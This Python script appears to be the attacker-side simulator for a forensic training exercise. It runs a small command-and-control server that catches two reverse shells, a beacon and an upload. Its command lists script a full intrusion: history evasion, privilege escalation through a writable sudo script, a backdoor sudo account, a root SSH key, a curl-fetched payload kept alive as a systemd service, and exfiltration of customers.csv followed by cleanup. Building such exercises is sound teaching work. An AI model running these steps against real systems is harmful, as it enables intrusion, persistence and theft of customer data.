#!/usr/bin/env python3
"""The far end of the capstone incident, in the container that runs the VM.

Serves the two files the intruder fetches, drives the two shells that call back, takes the
upload, and listens to the beacon. Everything it types is what an intruder would type, in
the order they would, slowly enough that the timestamps are apart.
"""
import http.server
import select
import socket
import threading
import time

ADDRESS = '203.0.113.77'
KEY = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHnq0mB1o7mE2y4mV7c1lq2b3Q9w0s8r5t6u7v8w9x0y ops@harborlight'
UNIT = '''[Unit]
Description=Portal metrics exporter
After=network-online.target

[Service]
ExecStart=/usr/local/bin/portal-metrics
Restart=always

[Install]
WantedBy=multi-user.target
'''


def log(text):
    with open('/work/c2.log', 'a') as out:
        out.write(time.strftime('%H:%M:%S ') + text + '\n')


class Files(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, directory='/work/serve', **kwargs)

    def log_message(self, fmt, *args):
        log('http ' + fmt % args)


class Upload(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        body = self.rfile.read(int(self.headers.get('Content-Length', 0)))
        log('upload %s %d bytes' % (self.path, len(body)))
        with open('/work/exfil.bin', 'wb') as out:
            out.write(body)
        self.send_response(200)
        self.send_header('Content-Length', '3')
        self.end_headers()
        self.wfile.write(b'ok\n')

    def log_message(self, fmt, *args):
        pass


def read(connection, seconds):
    end, seen = time.time() + seconds, b''
    while time.time() < end:
        ready, _, _ = select.select([connection], [], [], 0.2)
        if ready:
            piece = connection.recv(65536)
            if not piece:
                break
            seen += piece
    return seen


def operate(port, lines, done):
    listener = socket.socket()
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind((ADDRESS, port))
    listener.listen(1)
    connection, peer = listener.accept()
    log('shell on %d from %s' % (port, peer[0]))
    log(read(connection, 3).decode(errors='replace'))
    for line, pause in lines:
        connection.sendall(line.encode() + b'\n')
        log('> ' + line.splitlines()[0])
        log(read(connection, pause).decode(errors='replace')[-600:])
    open(done, 'w').close()
    while connection.recv(65536):                 # keep the shell open: it must be alive in the image
        pass


def beacon():
    listener = socket.socket()
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind((ADDRESS, 8443))
    listener.listen(4)
    while True:
        connection, peer = listener.accept()
        log('beacon from %s' % peer[0])
        threading.Thread(target=lambda c=connection: [None for _ in iter(lambda: c.recv(4096), b'')], daemon=True).start()


LOW = [('unset HISTFILE', 2), ('id', 2), ('uname -a', 2), ('cat /etc/passwd | tail -4', 2), ('sudo -l', 3),
       ('ls -la /usr/local/sbin/portal-backup', 2),
       ("echo 'sh /tmp/.r 4445 &' >> /usr/local/sbin/portal-backup", 2),
       ('sudo /usr/local/sbin/portal-backup', 4)]
ROOT = [('unset HISTFILE', 2), ('id', 2), ('hostname', 2),
        ('useradd -m -s /bin/bash svc-update', 3),
        ("echo 'svc-update:Harbor-Lights-9' | chpasswd", 3),
        ('usermod -aG sudo svc-update', 3),
        ("mkdir -p /root/.ssh && echo '%s' >> /root/.ssh/authorized_keys" % KEY, 2),
        ('curl -s -o /usr/local/bin/portal-metrics http://203.0.113.77:8000/metrics.py', 3),
        ('chmod 755 /usr/local/bin/portal-metrics', 2),
        ("cat > /etc/systemd/system/portal-metrics.service <<'EOF'\n" + UNIT + 'EOF', 3),
        ('systemctl daemon-reload && systemctl enable --now portal-metrics.service', 6),
        ('ls -la /srv/portal', 2),
        ('tar czf /tmp/.c.tgz -C /srv/portal customers.csv', 3),
        ('curl -s -X POST --data-binary @/tmp/.c.tgz http://203.0.113.77:8080/upload/customers.tgz', 4),
        ('rm -f /tmp/.c.tgz /tmp/.s', 2)]

threading.Thread(target=beacon, daemon=True).start()
threading.Thread(target=operate, args=(4444, LOW, '/work/low.done'), daemon=True).start()
threading.Thread(target=operate, args=(4445, ROOT, '/work/root.done'), daemon=True).start()
threading.Thread(target=http.server.ThreadingHTTPServer((ADDRESS, 8080), Upload).serve_forever, daemon=True).start()
http.server.ThreadingHTTPServer((ADDRESS, 8000), Files).serve_forever()
